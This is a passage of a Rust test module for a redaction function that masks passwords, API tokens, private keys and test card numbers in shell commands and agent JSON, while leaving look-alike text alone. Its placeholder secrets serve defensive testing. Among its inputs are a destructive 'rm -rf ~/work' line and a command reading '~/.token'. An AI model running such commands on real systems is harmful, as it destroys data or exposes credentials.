            ),
            ("export SECRET_KEY_BASE=abc123def456", "export SECRET_KEY_BASE=•••"),
            ("export APP_KEY=base64:abc123def456=", "export APP_KEY=•••"),
            ("export RAILS_MASTER_KEY=0123456789abcdef", "export RAILS_MASTER_KEY=•••"),
            (
                "export ENCRYPTION_KEY=abc123 SIGNING_KEY=def456 OPENAI_KEY=xyz789",
                "export ENCRYPTION_KEY=••• SIGNING_KEY=••• OPENAI_KEY=•••",
            ),
            (concat!("vault login hvs", ".CAESIJlU9JMYEhOPYv4KMYBgE3V2hlbGxvd29ybGQ"), "vault login •••"),
            (concat!("echo gl", "dt-abcdefghij0123456789 gl", "rt-ABCDEFGHIJ0123456789"), "echo ••• •••"),
            (
                "pyodbc.connect('DRIVER=x;SERVER=db;UID=sa;PWD=S3cret!x')",
                "pyodbc.connect('DRIVER=x;SERVER=db;UID=sa;PWD=•••')",
            ),
            ("npm config set _auth=dXNlcjpwYXNz", "npm config set _auth=•••"),
            ("//registry.x.test/:_auth=dXNlcjpwYXNz", "//registry.x.test/:_auth=•••"),
            (
                "{\"auths\":{\"ghcr.io\":{\"auth\":\"dXNlcjpwYXNzd29yZA==\"}}}",
                "{\"auths\":{\"ghcr.io\":{\"auth\":\"•••\"}}}",
            ),
            ("-----BEGIN PGP PRIVATE KEY BLOCK-----\nlQOYBF4x\n-----END PGP PRIVATE KEY BLOCK-----", "•••"),
            (
                "PuTTY-User-Key-File-3: ssh-ed25519\nComment: k\nPublic-Lines: 1\nAAAAC3Nz\nPrivate-Lines: 1\nAAAAIGQx\nPrivate-MAC: 0a1b",
                "PuTTY-User-Key-File-3: ssh-ed25519\nComment: k\nPublic-Lines: 1\nAAAAC3Nz\nPrivate-Lines: 1\n•••\nPrivate-MAC: 0a1b",
            ),
            // A dollar a shell takes as itself, or a secret that starts with one.
            ("export DB_PASSWORD='$uperS3cret!2024'", "export DB_PASSWORD='•••'"),
            ("export DB_PASSWORD='$uperS3cret'", "export DB_PASSWORD='•••'"),
            ("mysql -u root -p'$ecretP4ss' db", "mysql -u root -p'•••' db"),
            ("curl -u 'admin:$ecretP4ss' https://x.test", "curl -u 'admin:•••' https://x.test"),
            ("$env:DB_PASSWORD = '$uperS3cret'", "$env:DB_PASSWORD = '•••'"),
            ("export API_KEY=\"$API_KEY_PREFIX-abc123def456\"", "export API_KEY=\"•••\""),
            ("export HASH_PASS=$2b$12$KIXQJxQq3n", "export HASH_PASS=•••"),
            (
                "echo '$ecretP4ss' | docker login -u ada --password-stdin",
                "echo '•••' | docker login -u ada --password-stdin",
            ),
        ] {
            assert_eq!(redact(input), want, "{input}");
        }
        // Not secrets, before or after.
        for same in [
            // References.
            "export DB_PASS=$DB_PASS_FROM_VAULT",
            "PASSWORD=\"${PASSWORD}\" make deploy",
            "export TOKEN=$(cat ~/.token)",
            "export API_KEY=$1",
            "PGPASSWORD=$PGPASS psql",
            "export GOOGLE_APPLICATION_CREDENTIALS=$HOME/key.json",
            "$env:API_TOKEN = $env:VAULT_TOKEN",
            "export DB_PASSWORD=''",
            "echo $TOKEN | docker login --password-stdin",
            "echo \"$PW\" | sudo -S true",
            "printf '%s\\n' \"$PW\" | sudo -S true",
            "ConvertTo-SecureString $pw -AsPlainText -Force",
            "gh secret set API_TOKEN --body \"$(cat token)\"",
            "gh secret set API_TOKEN < token.txt",
            // Prose and look-alikes.
            "grep -rn \"password reset\" src",
            "git commit -m \"docs: password policy\"",
            "ALTER TABLE users ADD COLUMN password text",
            "git commit -m \"machine learning: password reset flow\"",
            "Machine Learning login page password field",
            "echo y | sudo pacman -S vim",
            "echo hello | sudo tee /etc/motd",
            // Flags that take no password.
            "mkdir -p x",
            "cp -p a b",
            "ssh -p 2222 host",
            "docker run -p 8080:80 nginx",
            "git add -p",
            "docker run --name mongo -p 27017:27017 mongo:7",
            "unzip archive.zip -d out",
            "cp archive.7z -p backup/",
            "7z a -p out.7z dir",
            "ldapsearch -x -W -D cn=admin",
            "keytool -list -storepass:env STOREPASS -keystore k.jks",
            "htpasswd -c .htpasswd ada",
            "htpasswd -B .htpasswd ada",
            "net use Z: \\\\srv\\share /persistent:yes",
            "net use \\\\srv\\share * /user:ada",
            // Keys that are no secret.
            "export PRIMARY_KEY=id",
            "export SORT_KEY=createdAt",
            "export PARTITION_KEY=tenant_id",
            "export CACHE_KEY=user:123",
            "PWD=/home/dev/project",
            "cd /x; PWD=/tmp ls",
            "aws s3 cp s3://b/key.txt .",
            "ssh-keygen -y -f key",
            "{\"auth\": \"required\"}",
            "grep \"PuTTY-User-Key-File-3:\" -r .",
            "echo Private-Lines: 1\nrm -rf ~/work",
            "curl https://x.test/api?signed=true",
        ] {
            assert_eq!(redact(same), same);
        }
        // A JSON target: a Docker config's "auth", by name.
        let t = r#"{"auths":{"ghcr.io":{"auth":"dXNlcjpwYXNzd29yZA=="}},"auth":"required"}"#;
        assert_eq!(redact_target(t), r#"{"auths":{"ghcr.io":{"auth":"•••"}},"auth":"required"}"#);
        // Cut short in a notification.
        for (input, want) in [
            ("Bash: export DB_PASSWORD='$uperS3", "Bash: export DB_PASSWORD='•••"),
            ("Bash: echo glrt-ABCDEFGH1234", "Bash: echo •••"),
            ("Bash: vault login hvs.CAESIJ1a2b", "Bash: vault login •••"),
        ] {
            assert_eq!(redact_cut(input), want, "{input}");
        }
    }

    /// redaction-false-positives: names, prose and code that only look like
    /// a secret stay readable; real keys stay masked. Test keys are written in
    /// pieces (`concat!`), so a secret scanner doesn't take them for live ones.
    #[test]
    fn what_only_looks_like_a_secret_stays() {
        for same in [
            "cd /srv/apps/risk-sk-dashboard-production",
            "pip install sk-video-processing-toolkit",
            "cd sk-learn-examples-and-more-text",
            "git commit -m \"Switch the API client to bearer authentication\"",
            "grep -rn \"bearer authorization\" src",
            "New-PSDrive -Name X -Credential (Get-Credential)",
            "echo 'token: ${{ secrets.GITHUB_TOKEN }}'",
            "echo 'password = os.environ[\"DB_PASSWORD\"]' >> app.py",
            "const password = process.env.DB_PASSWORD;",
            "password = os.getenv(\"DB_PASSWORD\")",
            "ldapsearch -x -b dc=x -s sub",
            "gh secret set API_TOKEN && echo done",
        ] {
            assert_eq!(redact(same), same);
        }
        assert_eq!(
            redact(r#"{"credentials":{"password":"S3cr3tP4ss","username":"ada"}}"#),
            r#"{"credentials":{"password":"•••","username":"ada"}}"#
        );
        for (input, secret) in [
            ("export OPENAI_API_KEY=sk-proj-abcdefghijklmnopqrstuvwxyz", "abcdefghijklmnop"),
            ("echo sk-ant-api03-abcdefghijklmnopqrstuvwxyz", "abcdefghijklmnop"),
            (concat!("echo sk-", "3f9a1c2b7d8e4f60a1b2c3d4e5f60718"), "3f9a1c2b7d8e4f60"),
            (
                concat!("echo sk-or-", "v1-0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"),
                "0123456789abcdef",
            ),
            (concat!("echo sk-", "lf-1234abcd-12ab-34cd-56ef-1234567890ab"), "1234abcd-12ab"),
            ("curl -H \"Authorization: Bearer abcdefghijklmnop\"", "abcdefghijklmnop"),
            ("curl -H 'X-Token: Bearer abcdefghijklmnop'", "abcdefghijklmnop"),
            ("curl --oauth2-bearer mysimpletokenvalue", "mysimpletokenvalue"),
            ("echo the bearer eyJhbGciOiJIUzI1NiJ9xyz", "eyJhbGciOiJIUzI1NiJ9xyz"),
            ("export DB_PASSWORD={Xk9#mP2q}", "Xk9#mP2q"),
            ("curl -b 'sid=abc123' https://x.test", "abc123"),
            ("curl --cookie sid=abc123 https://x.test", "abc123"),
        ] {
            let out = redact(input);
            assert!(!out.contains(secret), "{input} → {out}");
        }
        // `--secret=` stays masked: tools disagree on whether it names a
        // secret or holds one, and a name hidden by mistake leaks nothing.
        assert_eq!(redact("jwt encode --secret=my-jwt-signing-secret"), "jwt encode --secret=•••");
    }

    #[test]
    fn json_targets_are_masked_by_their_decoded_text_and_secret_names() {
        // json-escaped-targets-defeat-redaction: `\n` glued NAME=value to an
        // `n`, `\"` ended a quoted value early, and `"Authorization":"…"` had a
        // quote before its colon.
        let t = r#"{"env":"PATH=/bin\nAPI_TOKEN=supersecretvalue123","note":"x"}"#;
        let out = redact_target(t);
        assert!(!out.contains("supersecretvalue123"), "{out}");
        let t = r#"{"password":"$ecret-Value-1","max_tokens":4096,"query":"select 1"}"#;
        let out = redact_target(t);
        assert!(!out.contains("$ecret-Value-1") && out.contains("4096") && out.contains("select 1"), "{out}");
        let t = r#"{"headers":{"Authorization":"Basic dXNlcjpwYXNzd29yZA=="}}"#;
        assert!(!redact_target(t).contains("dXNlcjpwYXNzd29yZA"), "{}", redact_target(t));
        let t = r#"{"command":"mysql -p\"hunter2-long-pass\" -e 'select 1'"}"#;
        assert!(!redact_target(t).contains("hunter2-long-pass"), "{}", redact_target(t));
        // Not JSON: masked as text, as before.
        assert_eq!(redact_target("git status"), "git status");
    }

    #[test]
    fn a_bank_card_is_masked_in_groups_or_in_one() {
        // The makers' own numbers for trying things out: nobody's.
        for number in [
            "4111111111111111",
            "4111 1111 1111 1111",
            "4242-4242-4242-4242",
            "5555555555554444",
            "2223003122003222",
            "378282246310005",
            "3782 822463 10005",
            "6011111111111117",
            "3530111333300000",
            "9792000000000003",
        ] {
            assert_eq!(redact(&format!("card {number}, 12/28")), "card •••, 12/28", "{number}");
            assert!(is_secret(number), "{number}");
        }
        assert_eq!(redact("4111 1111 1111 1111 5555 5555 5555 4444"), "••• •••");
        for text in [
            // One digit off, a time, an order, a phone, an account, a hash, a fraction.
            "4111111111111112",
            "sleep until 1766520000000",
            "order 1234567812345670",
            "+90 532 111 22 33 44",
            "arn:aws:iam::123456789012:role/x",
            "git show 4111111111111111f",
            "0.4111111111111111",
            "id_4111111111111111",
            "2026-12-23 20:15:33 2026-12-23 20:15:34",
        ] {
            assert_eq!(redact(text), text);
        }
        assert_eq!(redact_target(r#"{"value":4111111111111111,"x":12}"#), r#"{"value":"•••","x":12}"#);
    }

    /// Nothing in `hunter2` says what it is: the agent's own sentence does.
    #[test]
    fn what_is_typed_where_a_sentence_names_a_password_is_masked() {
        let one = r#"{"action_summary":"Types the password","text":"hunter2"}"#;
        assert_eq!(redact_target(one), r#"{"action_summary":"Types the password","text":"•••"}"#);
        assert_eq!(redact(one), r#"{"action_summary":"Types the password","text":"•••"}"#);
        // As the phone lays it out, and a field given a number.
        let laid_out = "{\n  \"action_summary\": \"Enters the PIN\",\n  \"value\": 4821\n}";
        assert_eq!(redact(laid_out), "{\n  \"action_summary\": \"Enters the PIN\",\n  \"value\": \"•••\"\n}");
        // In a batch, whichever step says it; and where the text was cut.
        let batch = r#"{"actions":[{"action":"left_click","action_summary":"Clicks the password field"},{"action":"type","text":"hunter\"2"}]}"#;
        assert!(!redact_target(batch).contains("hunter") && !redact(batch).contains("hunter"));
        assert!(!redact(r#"{"action_summary":"Types the password","text":"hunt"#).contains("hunt"));
        // Any other sentence hides nothing.
        let plain = r#"{"action_summary":"Types the greeting","text":"Hello Anna"}"#;
        assert_eq!((redact_target(plain).as_str(), redact(plain).as_str()), (plain, plain));
    }

    #[test]
    fn a_sentence_that_names_a_secret_is_told_from_one_that_does_not() {
        for words in [
            "Types the password",
            "Shows the saved passwords",
            "Enters the PIN",
            "Enters the 6-digit code from the message",
            "Types the verification code",
            "Fills in the card number and CVC",
            "Enters the card details at checkout",
            "Pays with the credit card",
            "Copies the API key",
            "Writes down the recovery phrase",
        ] {
            assert!(names_secret(words), "{words}");
        }
        for words in [
            "Pins the tab",
            "Opens the card details",
            "Moves the card to Done",
            "Opens the code editor",
            "Applies the promo code",
            "Enters the postal code",
            "Presses the Tab key",
            "Opens the passport application",
            "",
        ] {
            assert!(!names_secret(words), "{words}");
        }
    }
}
